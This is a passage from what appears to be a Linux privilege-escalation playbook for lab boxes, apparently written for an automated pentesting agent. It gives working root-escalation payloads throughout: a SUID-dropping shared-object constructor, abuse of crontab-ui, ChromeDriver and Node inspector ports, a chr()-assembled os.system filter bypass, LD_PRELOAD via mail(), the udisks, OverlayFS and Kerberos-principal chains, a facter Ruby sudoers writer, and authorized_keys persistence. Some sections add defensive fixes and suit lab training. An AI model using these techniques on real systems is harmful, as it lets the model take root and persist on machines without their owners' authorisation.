injecting `-f <your.conf>` (single-token args survive the unquoted word-split)
pointing at a one-line `LoadModule x /tmp/e.so`; the `.so` is just

```c
__attribute__((constructor)) void go(void){ system("cp /bin/bash /tmp/.rb; chmod 4755 /tmp/.rb"); }
```

Compile natively on-target (`gcc -shared -fPIC -nostartfiles`), then `/tmp/.rb -p`.
The constructor fires during the dlopen, before any "not a real module" error.

## Services and internal ports

Something listening on 127.0.0.1 that is not exposed externally is usually
where the escalation lives — an unauthenticated admin panel, a Redis, a
database. Forward it out (see `references/pivoting.md`) and attack it.

**A localhost web UI that edits or runs a root-owned scheduler/config IS a root
shell — the only thing between you and root is its own auth.** crontab-ui,
Portainer, a Jenkins on localhost, a Cockpit, any "manage the cron/service/
container" panel that runs as root executes whatever you give it as root. Find
its credential before cracking anything: the panel's secret is routinely reused
from a world-readable file (`crontab-ui`'s store `/opt/crontabs/crontab.db` is
world-readable and a job's `zip -P <pw>` / `--password` argument *is* the Basic-
auth password; a `.env`, a compose file, or a systemd `EnvironmentFile` hold
others). Operational note: if the panel blocks *creating* a new job/object, **edit
an existing one** instead — crontab-ui's `POST /save` with an existing `_id`
rewrites that job's command, and `POST /runjob` fires it immediately as root.
Drop a SUID bash, then restore the original command. The class: enumerate what the
panel *controls*, not just that it exists, and reuse credentials into it.

**Map each localhost port to its owning UID before assuming it's harmless.**
`ps` may hide other users' processes (`hidepid`), but `/proc/net/tcp` still lists
every listener with its socket owner:
`awk 'NR>1{split($2,a,":"); print strtonum("0x"a[2]), $8}' /proc/net/tcp | sort -nu`
(field 8 = UID). A stack of "media"/"monitoring" daemons all owned by **UID 0**
is the tell: any command sink in one of them is a *root* command sink, not a
service-user one. Rank these by "runs as root" before "looks exploitable".

**UID 0 says "root", not "interesting" — eliminate the box's own runtime daemons
before you fuzz.** The same `/proc/net/tcp` trick that finds a root listener will
not tell you *which* root process owns it, and you cannot read root's
`/proc/<pid>/fd` from a low-priv shell. So before spending a wordlist on an
unidentified port, list the root processes already visible in `ps` and ask which
of them plausibly opens an HTTP socket. On any container host that is a short
list — `containerd`, `dockerd`, `docker-proxy` are all root, all Go, and all
capable of a debug/metrics listener on a high loopback port. Cheap discriminators,
in order: (1) does a known daemon explain it; (2) does the service's own package
or config document a debug/metrics address; (3) only then fuzz. **A non-default
404 body is not evidence of a bespoke service** — plenty of standard daemons ship
a custom string, and treating "this isn't Go's default 404" as proof of a custom
app is how half an hour disappears into a runtime's debug endpoint.

**A root daemon whose auth secret is a readable file is pre-authenticated for
you.** Web/agent daemons commonly sign requests or check a token; read the
verifier before trying to crack anything. Two recurring own-goals turn the
"secret" into a public value:
- the stored credential *is already the hash*, and the code accepts that stored
  value **as the signing key** — so possession of the world-readable hash (no
  crack) forges valid admin requests;
- an inter-node/cluster token doubles as a full API bypass when replayed.

Then look for the config-as-command-sink: a field the (now-authenticated) admin
API writes into the daemon's own config that later runs as a shell command —
event hooks, notification "run a command", `on_*`/`ExecStart*`. Set it, then find
the daemon's *own* synchronous trigger (a webcontrol `action/…`, a "test",
`emulate`) so you don't wait on a natural event. Class example: a root-owned
CCTV/monitoring UI where the request signature key is the readable admin-password
hash and a "command notification" field is appended to the capture daemon's
`on_event_start`. Pin the version, read the verifier and the config mapping,
choose the sink — never memorise one product's recipe.

**A browser-automation server (ChromeDriver/Selenium, geckodriver, Playwright)
running as root on a loopback port is local root — two primitives, both plain
unauthenticated HTTP to the port** (WebDriver/CDP has no auth by design; default
ports 9515 chromedriver / 4444 selenium). Find it with the loopback-port + UID-0
sweep above.
- *Arbitrary read as root:* create a session
  (`{"goog:chromeOptions":{"args":["--headless=new","--no-sandbox"]}}` — root
  Chrome refuses the sandbox), `POST /session/<id>/url {"url":"file:///root/…"}`,
  then `GET /session/<id>/source` — the page source is the file, read with root's
  rights. Reads `root.txt`, `/etc/shadow`, root's keys.
- *Arbitrary execution as root:* ChromeDriver execs whatever
  `goog:chromeOptions.binary` names, **as root**. Point it at a script you own
  (`{"binary":"/dev/shm/x.sh","args":["--headless"]}`); the session creation
  "fails" because your script isn't a browser, but the script already ran.
  **Prefer dropping a key into `/root/.ssh/authorized_keys` over a SUID copy** —
  `/tmp` and `/dev/shm` are frequently `nosuid`, which silently neutralises a
  SUID `bash` (the bit is set, `id` still shows your uid). Drive it as `dev` with
  `urllib` straight to `127.0.0.1:9515`; no tunnel needed once you have a shell.

**A Node.js process started with `--inspect`/`--inspect-brk` is code execution as
that process's user — and on lab boxes that process is often root.** The V8
inspector (default `127.0.0.1:9229`) is CDP with *no authentication by design*;
anyone who can reach the port runs arbitrary JS in the target process. Find it in
the loopback-port + UID-0 sweep, or straight from `ps aux | grep -- --inspect`
(a systemd unit with `User=root` + an `ExecStart` that still carries `--inspect`
is the classic "debug flag left in production" tell — read the unit for the
confirmation). It is normally localhost-bound, so forward it out through whatever
foothold shell you have (`ssh -L 9229:127.0.0.1:9229 user@host`). Then: `GET
http://127.0.0.1:9229/json/list` for the `webSocketDebuggerUrl`, open that
WebSocket, and send one `Runtime.evaluate` whose `expression` is
`require('child_process').execSync('<cmd>').toString()` (fall back to
`process.mainModule.require(...)` if `require` isn't in scope; set
`returnByValue:true,awaitPromise:true`). Command output comes straight back in
the CDP reply — synchronous, egress-independent. Prefer dropping a key into
`/root/.ssh/authorized_keys` for persistence over a SUID copy (same `nosuid`
caveat as above). The reasoning generalises to any interpreter debug port exposed
as root (Python `debugpy`/`5678`, JDWP, Ruby, PHP Xdebug).

## Password reuse

Every password you have found, tried against every user in `/etc/passwd`, plus
`su`. This resolves a large fraction of lab boxes and costs nothing.

## Containers

If `/.dockerenv` exists, the cgroup shows docker/lxc, or `hostname` is a short
hex — you're in a container, and "root" here is not the host. The escape is
usually a mounted socket or an over-broad capability, not a kernel bug. Full
escape catalog (docker.sock, privileged, `CAP_SYS_ADMIN` release_agent,
`SYS_PTRACE`, `SYS_MODULE`, host mounts, `/proc` tricks) is in
**`references/containers.md`**.

If there is a Kubernetes service account (`/var/run/secrets/kubernetes.io/…`) or
the host runs a cluster (k3s/kubeadm/microk8s), the container is usually one step
of a larger chain — enumerate the SA's RBAC and the kubelet before reaching for a
local exploit. See `references/kubernetes.md`.

## A root service that evaluates filtered input — a char allow-list is not a sandbox

A common lab privesc is a root-owned local helper (a Flask/socket daemon on
`127.0.0.1`, a cron consumer, a notification/formatter) that takes attacker
data and feeds it to a language `eval`/`exec`/template engine, "protected" by an
input regex. Enumerate them: `ps -eo user,cmd | grep -iE 'python|node|ruby|perl'`
for root interpreters, `ss -ltnp` for loopback listeners, and read any
root-run script you can (`/usr/local/bin/*.py`, systemd units). Then read *how*
it uses your input, not whether it filters it.

The reasoning that beats the filter:

1. **Find the sink.** A double-templating shape is the classic tell —
   `eval(f"f'''{template}'''")` where `template` already interpolated your field,
   so a `{...}` in your input survives the first pass as text and is *evaluated*
   by the second. Same class: `Template(...).render()`, `%`-format with a
   `__getitem__`, `subprocess(..., shell=True)` on a "sanitised" string.
2. **Read the allow-list for what it still permits, not what it blocks.** A
   regex like `^[a-zA-Z0-9._'"(){}=+/]+$` blocks spaces, commas and `;` — which
   *looks* airtight for command building — but leaves `() {} . + / ' "`. That is
   enough to call functions and index attributes.
3. **Rebuild every forbidden byte at runtime.** Whatever the eval scope already
   imports is yours (`os`, `sys`, `subprocess` — check the file's imports), and
   built-ins (`chr`, `getattr`, `bytes`) are always in scope. Forbidden chars
   come from `chr(N)`: space `chr(32)`, `;` `chr(59)`, `,` `chr(44)`. Assemble a
   shell string with `+`, keeping every literal fragment inside the allow-list:
   `os.system('cp'+chr(32)+'/bin/bash'+chr(32)+'/tmp/x'+chr(59)+'chmod'+chr(32)+'+s'+chr(32)+'/tmp/x')`.
   No commas are needed because `chr` and `os.system` are single-argument; if you
   need multi-arg calls, `exec(<chr-built string>)` sidesteps the comma ban
   entirely — the real program lives inside the built string, not your literal.
4. **Satisfy the delivery precondition.** These helpers often gate on
   `remote_addr == 127.0.0.1` or a Unix socket — you already have a local
   foothold, so send from the box (raw socket / `python3`, since `curl` may be
   absent). Prefer a **side-effect** payload (drop a SUID `bash`, write
   `authorized_keys`) over a reverse shell: the response usually shows only the
   function's return value (e.g. `os.system`'s exit code `0`), not stdout.

Fix to cite in the report: never evaluate templated data — compute the value and
interpolate with `.format()`/concatenation, or `str.format_map` over a fixed
field set. An input allow-list does not contain an interpreter that has `os` in
scope.

## A root "sandbox" that runs your code — attack the sandbox's own config, not just its function ban

A stronger variant of the above: a root daemon runs your submitted code inside a
*real* interpreter sandbox — PHP `disable_functions` + `open_basedir`, a Python
`RestrictedPython`, a seccomp/`unshare` jail — and returns errors, so exec is
genuinely blocked. Do not stop at "functions disabled". Enumerate the daemon
(`ps -eo user,cmd`, `ss -lxp`/`ss -ltnp` for its socket, pull the binary and
`strings` it), then read *how the sandbox is configured* and *which non-exec
capabilities survive*.

1. **Get an output oracle first.** Make the code throw (`throw new Exception(...)`,
   raise) and read the returned error — it usually reflects the message. Use it to
   dump the real environment: uid (often 0), the active `open_basedir`, whether
   `FFI`/`putenv`/`mail`/`file_put_contents`/`copy`/`readfile` are still callable.
   Confirm you are the privileged uid before investing.
2. **The self-writable policy file is the bug.** If the config that *defines* the
   restrictions (`php.ini` with `disable_functions`, an `EnvironmentFile`, the
   allow-list source) is owned by the runner's uid **and sits inside its own
   `open_basedir`**, and a file-write primitive is not disabled
   (`file_put_contents`, `copy`, `rename`, `fwrite`), the sandboxed root process
   can rewrite the rules for the *next* invocation: submission 1 `copy()`s a
   backup then blanks `disable_functions`/`open_basedir`; submission 2 calls
   `system()` as root. `ini_set` being disabled does not save it — the file write
   does the same job, and `ini_restore('open_basedir')` won't help if the master
   value is equally restrictive.
3. **Otherwise reach exec without the exec functions.** `putenv("LD_PRELOAD=…")`
   + `mail()`/`error_log($m,1,…)` runs the mailer (or the `/bin/sh` `popen`s at
   the C level) with your preload — write the `.so` somewhere the loader can read
   (open_basedir does not gate the LD_PRELOAD path; write it *inside* open_basedir
   if file writes are constrained). `FFI` if enabled is instant. A `readfile`
   left enabled reads any file the open_basedir permits.
4. **Delivery is per-principal.** The socket is typically `root:<grp> 0660`
   (`SO_PEERCRED`), so you must first be in that group — usually the box's "user"
   account, reached by an earlier step. Use a side-effect payload (SUID bash,
   sudoers drop-in); the response is accept/reject or an error string, not stdout.

Fix to cite: run the validator as an unprivileged dedicated user in a locked-down
namespace; keep its policy file **outside** `open_basedir` and read-only to the
runner; disable the file-write and process-spawn helpers too
(`file_put_contents`/`copy`/`putenv`/`mail`); and prefer a non-executable
constraint DSL over running untrusted code at all. Cleanup note: **if you rewrite
the policy file, restore it from your backup** — a blanked `disable_functions`
left behind weakens the box for the next user (the lab's periodic reset may also
revert `/opt/<svc>`, but do not rely on it).

## A local daemon that mounts/handles attacker media as root (udisks/polkit class)

A privileged D-Bus service that acts on a device or filesystem *you* supply is a
root primitive whenever the polkit action is reachable by your session. The
transferable reasoning:

1. **What is your polkit context?** Actions gated `allow_active` need an *active*
   session. Read it with `gdbus call --system --dest org.freedesktop.login1
   --object-path /org/freedesktop/login1 --method
   org.freedesktop.login1.Manager.CanReboot` (`yes` = active, `challenge` = not).
   A remote SSH session is usually not active — **but a PAM/login misconfig can be
   coerced into one.** On openSUSE, dropping `~/.pam_environment` with
   `XDG_SEAT OVERRIDE=seat0` / `XDG_VTNR OVERRIDE=1` makes `pam_systemd` register
   the *next* login as seat0/vt1 = physically present (CVE-2025-6018). Reconnect,
   re-check `CanReboot`.
2. **What does the daemon do with your input as root?** udisks `Filesystem.Resize`
   mounts your image **as root without `nosuid`** for the duration of the resize
   (CVE-2025-6019, udisks2/libblockdev). Anything it mounts, formats, or executes
   on your behalf is the sink.
3. **Plant a root-owned setuid binary on the medium and race the window.**
   `udisksctl loop-setup --file img` then trigger the resize; a tight loop execs
   `<mountpoint>/xpl -p` while it is briefly mounted.

Building the image needs care and is where most attempts fail:
- The suid binary must be **root-owned at creation time** — you need root on the
  build host. No loop-mount available? `mkfs.xfs -p <protofile>` bakes a
  `uid=0`, mode-`04755` inode with no mount (`xpl -u-755 0 0 /path/to/bash`);
  verify with `xfs_db -c 'inode N' -c 'print core.mode core.uid'`.
- Use the **target's own** `bash` (glibc/ABI match), not the container's.
- **XFS refuses a duplicate-UUID mount** — a leftover mount from a prior run pins
  the UUID and every fresh loop of the *same* image then fails to mount
  ("wrong fs type, bad superblock") and the race silently never wins. Rebuild so
  `mkfs.xfs` assigns a new UUID.
- Cleanup gotcha: a suid `bash -p` has euid 0 but **ruid ≠ 0**, and util-linux
  `umount` refuses ("must be superuser"); `setuid(0)` first (one-line python).

**The pointer to this class is often left in plain sight** — read `/var/spool/mail/*`
and MOTD/notice files. A "security notice about unusual `udisksd`/`<daemon>`
activity" is the box telling you which local service to attack.

## Unprivileged user namespaces as a local-root primitive (OverlayFS / FUSE class)

Distinct from a memory-corruption kernel bug: this class is a *logic* flaw
reachable by any user who can create a user namespace, so treat it before the
"last resort" section below. The lever is that inside a userns you are UID 0 and
can `mount` filesystems, and several of those mounts mishandle ownership or
setuid bits. **Enumerate the preconditions first — they are cheap and they tell
you whether the whole class is even on the table:**

```bash
cat /proc/sys/user/max_user_namespaces          # >0 → unprivileged userns allowed
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null   # missing/0 → not restricted
ls -l /dev/fuse; which fusermount fusermount3    # FUSE reachable?
ls /usr/include/fuse* ; which gcc                # can the PoC build ON the box?
uname -r                                         # pin the exact kernel, then hunt the CVE
```

The recurring bug is a **SUID copy-up**: OverlayFS copies a file up from its
`lowerdir` into the `upperdir` without checking that the file's owner is mapped
in the caller's namespace, so a **root-owned setuid** file served from a
*lower* layer becomes a genuine root-setuid binary in the upper layer. Serving
that lower file from a **FUSE** mount is what lets an unprivileged user present a
`root:root` mode-`4755` inode in the first place. The 2023-era instance is
CVE-2023-0386 (kernels < 6.2, mainline 5.15.x included) — as method:

1. FUSE server exposes one file as `-rwsrwxrwx root:root`
   (`./fuse ./lower ./payload`).
2. In a `CLONE_NEWUSER|CLONE_NEWNS` child, map `0 <uid> 1`, `mount -t overlay`
   with `lowerdir=<fuse>`, and touch a file in `merge/` to force the copy-up.
3. `./upper/<file>` is now real-root SUID — exec it (make the payload a shell or
   a reverse-shell stub for a non-interactive run).

Because the preconditions include `gcc` + `libfuse-dev` here, **build on the
target** (glibc/ABI match) rather than fighting a cross-compile from the
container. The public PoC is a compact `make all`; read its `exp.c` so you know
which step is the copy-up. Keep the exact CVE/version in `local.md`, not here —
what transfers is *pin the kernel, check userns+FUSE are open, look for a
mount-side ownership/setuid mishandle*.

**The pointer to this class, too, is often in plain sight** — the same
`/var/spool/mail/*` / MOTD read from the udisks section applies: a notice naming
"OverlayFS / FUSE" or "kernel CVEs this year" is the box telling you to pin the
kernel and hunt this class.

## A Linux host joined to a Kerberos realm — the realm can name your local root

A Linux box that is a domain/realm member (`sssd`, `realmd`, `winbind`, a
`/etc/krb5.conf` naming a KDC, or a `*.keytab` on disk) has outsourced part of its
authentication to the directory. The mapping is **by name**: the default rule is
that `alice@REALM` may act as the local account `alice`, and that rule is applied
to *whatever* principals the realm contains — including ones created after the host
was joined.

So on such a host, **being able to create a principal is being able to pick which
local account you map to.** Creating a realm principal called `root` and then
`kinit`-ing it maps to local `root`:

```bash
ls -l /etc/krb5.keytab /etc/*/*.keytab /var/lib/sss/          # is this host realm-joined?
klist -k <file>.keytab                                        # which principal does it carry?
kinit -kt <file>.keytab <principal>                           # keytab = passwordless credential
# with directory write (e.g. CreateChild on an OU):
samba-tool user create root '<pw>' --url=ldaps://<dc>
kinit root@REALM
ksu root                                                      # or: ksu, su -, sudo -i
id
```

Three details decide whether this lands:

- **The keytab is the credential.** A readable `*.keytab` needs no password and is
  usually owned by the service account that runs a daemon — so a foothold as that
  daemon is a directory credential, not just a local one. `klist -k` names the
  principal; `kinit -kt` turns it into a TGT. Treat every keytab found in a sweep
  the way you treat a private key.
- **What may create a principal is broader than "domain admin".** `CreateChild` on
  a single OU — the kind of delegation handed to a migration, provisioning or
  runner account — is enough, and it is invisible to an ACL sweep that only looks
  for edges onto users and groups. Enumerate rights on **containers and OUs**, not
  just on principals.
- **`ksu` is fussy about how it is invoked.** It authorises through `.k5login` (or
  the default name rule when no `.k5login` exists) and its non-interactive
  `-e <cmd>` path takes a different, stricter route than the interactive one. If
  `ksu -e` refuses, try plain `ksu <user>` on a real PTY before concluding the
  mapping is not there — an upgraded shell is a precondition, not a nicety.

**The class, stated generally:** wherever a local authorisation decision is
delegated to a remote naming authority, *write access to that authority is local
privilege*. The same shape appears with LDAP-backed `sudo` rules, an SSH CA that
signs on name, and NIS/`nsswitch` sources — and it is why "who can create objects
here" is a privilege-escalation question, not an inventory question.

**Defensively:** name-based mapping needs an explicit allow-list
(`.k5login` per account, `auth_to_local` rules, `sssd`'s `simple_allow_users`), a
keytab must not be readable by the accounts that merely *use* the service, and no
delegated account should hold `CreateChild` on a container without a corresponding
deny on privileged names.

## Kernel exploits — last resort

Only when enumeration is genuinely exhausted. They crash lab boxes and
demonstrate nothing interesting. If you must: match the exact kernel version,
prefer a well-reviewed PoC (DirtyPipe CVE-2022-0847, PwnKit CVE-2021-4034,
Dirty COW on ancient boxes), and note that PwnKit is a `pkexec` misconfiguration
rather than a kernel bug — check for it early, it is common on older lab images.

## Root job that *copies* files you can write — modes travel with the file

The archive-extraction class below has a quieter sibling that needs no archive, no
filter bypass and no CVE: **a privileged job that copies a directory an
unprivileged principal owns, preserving permission bits.** `cp -a`/`-p`, `rsync
-a`, `tar` piped through, `install -p`, and any application-level backup that
"copies the data directory" all do this. The copy runs as root, so every file it
writes is *root-owned*, and it keeps the **source** file's mode — so a mode-`6777`
file you plant in the source directory comes out the other side as a root-owned
SUID+SGID binary that you can execute.

The reason this is easy to miss is that the writable directory and the root-owned
output directory are usually far apart, and the output directory is often
`root:root 0755` — correctly locked down, which reads as "nothing can be planted
here". Nothing can be planted there *directly*; the job plants it for you.

**Reasoning, in order:**

1. **Find a periodic or triggerable root job that reads from a path a service
   account owns.** `/etc/cron.*`, systemd timers, and the product's own
   backup/maintenance script. The source is the interesting half — a data
   directory, a spool, an upload tree.
2. **Establish that modes survive the copy.** Plant a marker with an unusual mode
   in the source (`chmod 4755 marker`), wait a cycle, `ls -l` the destination. If
   the bits came through and the owner is `root`, the primitive is live. Do this
   before writing anything else — it is one cycle and it settles the question.
3. **Check the destination mount, not just the directory.** `findmnt -no OPTIONS
   -T <dest>`; `nosuid` there makes the setuid bit inert and you want a different
   sink (something root later executes) instead.
4. **Traversal, not write, is what you need on the destination.** You never write
   to it; you only need `x` on the path to run what landed there.

```bash
# in the writable source directory
cp /bin/bash ./bash && chmod 6777 ./bash
# after the next cycle
ls -l <dest>/bash            # -rwsrwsrwx 1 root root  →  primitive confirmed
<dest>/bash -p -c 'id'
```

**Read the job for the trap before you attack the obvious verb.** These scripts
typically end in an archive step (`zip -r`, `tar -czf`) and the reflex is to chase
symlink following there. Check what the *copy* step does with symlinks first: most
copiers skip or recreate them rather than dereferencing, and some (a database's
own base-backup tool, for instance) fail outright when they meet one — so the
symlink route can be a dead end while the mode-preservation route beside it is
clean and instant. The transferable question is not "does anything here follow a
symlink" but **"what property of my file does this root-run job carry across the
boundary"** — mode bits, ownership, xattrs, and the name itself are all candidates.

**Defensively:** a backup should not run as root, and if it must, it should strip
SUID/SGID on the way in (`rsync --chmod=ugo-s`, or `find <dest> -perm /6000
-delete` after the copy) and treat any service-owned source directory as untrusted
input. `nosuid` on the destination partition breaks it independently.

## Root job that extracts an attacker-influenced archive

A root cron/sudo/service that unpacks a tarball, zip, git tree or API response
into a directory is a classic arbitrary-write primitive. The modern trap is that
the *safe-looking* mitigations are version-dependent — a script can look hardened
and still be exploitable because the interpreter under it is old.

**Reasoning, in order:**

1. **Who writes the archive, who runs the extract?** If a lower-privileged user
   can place the archive in a directory a root job extracts, you control the
   contents. Group-writable "spool"/"backup"/"incoming" dirs are the tell.
2. **Read the extractor and pin the *interpreter/library* version, not just the
   code.** Python `tarfile.extractall(filter="data"|"tar")` is only as safe as the
   Python running it: the "data"/"tar" filters were bypassable until the June-2025
   fixes (CVE-2025-4517 / CVE-2025-4138 / CVE-2025-4330 / CVE-2024-12718; fixed in
   3.12.11, 3.13.5, 3.9.23, 3.10.18, 3.11.13). A sudo rule that pins a *custom*
   interpreter path (`/usr/local/bin/python3`) is itself a version flag — run
   `sudo <that exact binary> --version`; it is often deliberately behind.
3. **Pick the primitive to the write target.** Arbitrary root-owned write →
   `/etc/sudoers.d/<x>` (`user ALL=(ALL) NOPASSWD:ALL`, instant, parent always
   exists), `/etc/cron.d/<x>`, or `~root/.ssh/authorized_keys` (needs the dir).
   Prefer a target whose parent directory already exists.
4. **No filter at all (old code) = plain tar-slip:** a member named
   `../../../etc/...` or a symlink member pointing outside writes anywhere. Test
   this first; it needs no CVE.

**The CVE-2025-4517 shape (data-filter bypass), as an example of the class:** the
containment check uses `os.path.realpath()`, which silently stops resolving once a
path exceeds `PATH_MAX` (4096) and falls back to string manipulation — so a symlink
chain of long-named dirs makes the filter believe a link resolves *inside* the
staging dir while the kernel follows it to `/`. A public generator builds N
long-dir/short-symlink pairs + a 254-char `..×N` escape symlink + an `escape`→`/`
link, then a member `escape/<abs/path>` writes as root. Match the generator's
destination-length and depth-to-root to the real staging path. Keep the box-specific
recipe in `local.md`; the transferable rule is **"extract-as-root + old interpreter
= arbitrary write, even with a filter set."**

## Root wrapper that *sanitizes then re-reads* an attacker-controlled path (strip-and-write-back)

A common "safe" shape for a `sudo` backup/archive/deploy wrapper: read a path (or a
JSON field of paths) from a file you supply, **strip the dangerous bit once**, write
the cleaned value **back to the same file**, check it against an allow-list, then
hand the *file* to a root tool that re-reads it. Three independent weaknesses to
check, in order:

1. **The strip is a single, non-recursive pass.** `sed 's|\.\./||g'`,
   `str.replace("../","")`, `jq 'gsub("\\.\\./";"")'` all remove `../` *once* — so a
   token that *becomes* `../` after one removal survives. `....//` → `../`;
   `..././` → `../`. Feed `/allowed/....//....//target`: after the pass it is
   `/allowed/../../target`, which still begins with the allowed prefix (the
   allow-list is checked on the *post-strip* string) yet escapes to `/target`. This
   is the same `....//` bypass the traversal notes use — it applies to privesc any
   time the sanitizer is a fixed-string removal rather than `realpath`.
2. **The write-back is load-bearing — so its *filesystem location* matters.** The
   root tool re-reads the file from disk; the cleaned value only reaches it if
   step-2's write succeeds. If that write fails you silently feed the tool your raw
   (un-normalized) value, which usually just errors. **EACCES on a write while
   running as root is the AppArmor tell**: a confined helper (and a backup tool that
   only ever touches `/home` and `/var` is a prime candidate) is denied writes
   outside its profile — and the script's own allow-list paths name the permitted
   dirs. Stage your input file *under one of those allowed directories* (not `/tmp`)
   and the write-back lands.
3. **Where does the output go, and who can read it?** A root archive of a directory
   you chose, dropped world-readable into a dir you control, is game over without
   ever needing a shell: extract it for `root.txt` and `~root/.ssh/id_*`. Check the
   output file's mode.

The fix to name is `realpath`/`readlink -f` + a prefix-containment test on the
*resolved* path (recursive strip or outright rejection of `..`), and non-world-
readable backup output. Keep the box-specific JSON in `local.md`; the transferable
rule is **"a one-pass path sanitizer is not containment, and a root helper that
can't write outside /home,/var is telling you its own confinement."**
*(code.htb: `sudo backy.sh` → `jq gsub` one-pass + `/var/....//....//root`.)*

## sudo a tool that loads user-supplied code (facter, and the class)

A `sudo` grant for a program that *loads code or plugins* is root, even when the
program looks inert. The tell is any tool with a `--custom-dir` / `--module-path` /
`--require` / `-e` / config-include flag, or one that auto-loads files from a
directory you can write.

**Puppet `facter` is the canonical example.** `(ALL) NOPASSWD: /usr/bin/facter`
loads *custom facts* (Ruby) from `--custom-dir <dir>`:

```ruby
# <dir>/pwn.rb
Facter.add(:pwn) do
  setcode do
    File.write("/etc/sudoers.d/zz", "user ALL=(ALL) NOPASSWD:ALL\n"); File.chmod(0440,"/etc/sudoers.d/zz")
    "x"
  end
end
# sudo /usr/bin/facter --custom-dir <dir> pwn   (facter runs under use_pty -> ssh -tt)
```

The non-obvious trap: **facter drops privileges for shelled-out commands but runs
in-process Ruby as root.** A `` `cmd` ``/`system(...)` in the fact runs as the
calling user (the SUID copy comes out user-owned, useless); pure Ruby
(`File.read`/`File.write`/`File.chmod`) runs with `Process.euid == 0`. Do the
privileged work in Ruby, not shell. Confirm with `File.write("/tmp/e","#{Process.euid}")`.

Generalises: before writing off a `sudo`-able tool, check whether it interprets a
language or loads modules/config from an attacker-controllable path — Ruby
(`facter`, `rake -f`, `gem`), Python (`-c`, `PYTHONPATH`, `ansible` module dirs),
Perl, Lua, or any `--config`/`--include` that pulls executable content. If it does,
that is the root primitive, no memory-corruption needed.

**Recon/automation frameworks that load modules or templates from a path you
name are the same primitive.** A config/preset key that points the tool at a
"custom modules" / "custom templates" directory makes it `import`/`exec` files
from there: the import itself is code exec as whoever runs the tool. Read the
loader to tell a *metadata-only* scan (`ast.parse`, safe) from an actual *load*
(`importlib.spec_from_file_location`+`exec_module`, runs) — only the second is
the sink, and it fires when the module is *enabled*, so you usually need to both
drop the file in the dir and name it in the enable list, plus whatever minimal
target makes the tool start work. Same shape as Terraform `dev_overrides`,
Ansible `library`/`module_utils`, nuclei custom templates. *Compact example —
bbot:* a preset's top-level `module_dirs:` + `modules: [pwn]` makes `sudo bbot -p
p.yml -t x` import `pwn.py` as root; payload in module top-level and/or
`async def setup`. The module needs valid `watched_events`/`produced_events` so
the AST preload accepts it.

**The cleanest instance is a config that *is* a command list.** Backup,
configuration-management and job-runner tools (npbackup, borgmatic, restic
wrappers, backup schedulers) take an explicit `-c <config>` and their config
declares `pre_exec_commands` / `post_exec_commands` (or `hooks:`,
`before_backup:`, `on_error:`) that the tool shells out *as its own user*. Sudo
that tool with a caller-supplied config path and you do not even need a language:
copy the app's own readable config, add one `pre_exec` line, point `-c` at your
copy, and run the operation (`-b --force`). The hook fires before the real work,
so it runs even when the backup itself fails (unreachable repo, size threshold).
Confirm with `id > /tmp/x` in the hook. *(npbackup-cli 3.x: group
`pre_exec_commands` ran as root before the backup.)*

**The same primitive without sudo: a backup *daemon* running as root with a UI/API
and a user-editable hook.** When the backup tool is a long-running service bound to
localhost (restic web UIs, scheduler daemons), you do not need a sudo rule — you need
its *credentials*, and those are routinely recoverable from a **world- or
group-readable backup**. The shape recurs: a privileged group (e.g. `sysadm`) can read
`/var/backups/<tool>.tar`, which contains the daemon's own config
(`.config/<tool>/config.json`) with the admin **password hash**; crack it offline
(often bcrypt, sometimes base64-wrapped) and log into the service, which runs as root.
From there any "run a command" feature is root RCE — the same hook idea, driven over
the API. The quirk to expect on an API-driven config: adding a repo/job may be a
two-step (an `AddRepo`-style call that mints a required `guid` and persists, *then* a
`SetConfig` that adds the plan referencing it), after which you trigger the operation
(`Backup`) to fire a `pre`/`snapshot-start`/`on-error` hook. Characterise the service
on localhost early: an odd high port bound to `127.0.0.1` owned by root is exactly this
class. *(Backrest on `127.0.0.1:9898`: readable root backup → `backrest_root` bcrypt →
command hook on snapshot-start ran as root.)*

**A root localhost service whose own source you can read is a spec for its
undocumented endpoints — read it before guessing.** When an odd `127.0.0.1` port
is owned by root (map UID with `ss -ltnp` as root, or match the `ps` line) and
its script is readable by the user you landed as (common: the service lives in a
non-privileged home or an app dir owned by a lower user, e.g. `/opt/<svc>` owned
by `analyst` but *run* as root), read the file end to end. An "operations"/"admin"
API will often define tools or routes that are deliberately absent from its own
`/tools/list` or help output but still callable — a hidden credential/file dump
(`open('/root/.ssh/id_rsa').read()` returned in JSON), a "debug mode", an
arbitrary-command field. Auth is frequently a single static `X-API-Key` whose
value is sitting in a readable file in the lower user's home (`~/.<svc>_key`) or
hard-coded in the very source you just read. The privesc is then one authenticated
request — no crack, no hook, no restart — so **a user-readable API key gating a
root-run service is itself the escalation, not merely a credential.** Distinguish
the live primitive from decoys: the same source may hard-code fake-looking
password/token dumps; the one that matters reads a *real file* at call time.
*(class: internal "ops" MCP/REST daemon running as root, hidden `_admin_dump`
tool leaking root's SSH key, API key from a world/group-readable home file.)*

## The sudo target's *configuration* is part of the trust boundary — read `Defaults`, not just the command

A sudo rule can pin the absolute binary, the working directory and a single
subcommand, and still be a root shell, because most real tools read a config file
*before* they do anything — and they look for it in `$HOME`.

**So read the `Defaults` line first, every time.** `sudo -l` prints it above the
rules and it is routinely skimmed past:

```
Defaults  !env_reset, env_delete+=PATH, secure_path=..., use_pty
```

`env_reset` is the sudo default and it clears the caller's environment.
`!env_reset` keeps it. A rule with `!env_reset` that then deletes `PATH` is the
dangerous shape: it looks like environment inheritance was considered, and it
leaves `HOME` (and every tool-specific `*_CONFIG*` variable) intact. The same
applies to a stray `env_keep += "HOME"` under an otherwise normal `env_reset`.

Then ask what the target opens before it acts:

```bash
sudo -l                                   # read the Defaults line, then the rule
strace -f -e trace=openat -o /tmp/o <target> <same args>   # or: ltrace / read the man page
grep -nE 'HOME|CONFIG|RC$' <(strings $(command -v <target>))
ls -la ~/.<tool>rc ~/.config/<tool> ~/.<tool>.d   # who owns what it will read?
```

Any of these in the caller's home is arbitrary root execution: `~/.terraformrc`
(`provider_installation { dev_overrides {} }` → the plugin binary is fork/exec'd),
`~/.gitconfig` (`core.pager`, `core.sshCommand`, `[alias]`), `~/.ansible.cfg`
(`library`, `roles_path`), `~/.my.cnf`, `~/.psqlrc`, `~/.curlrc`, `~/.npmrc`,
`~/.wgetrc`, `~/.gdbinit`, `~/.rclone.conf`.

**Compact example — Terraform.** `(root) /usr/bin/terraform -chdir=/opt/x apply`
with `!env_reset`: `~/.terraformrc` is user-owned, so repoint the override at a
directory you control and drop an executable named `terraform-provider-<name>`
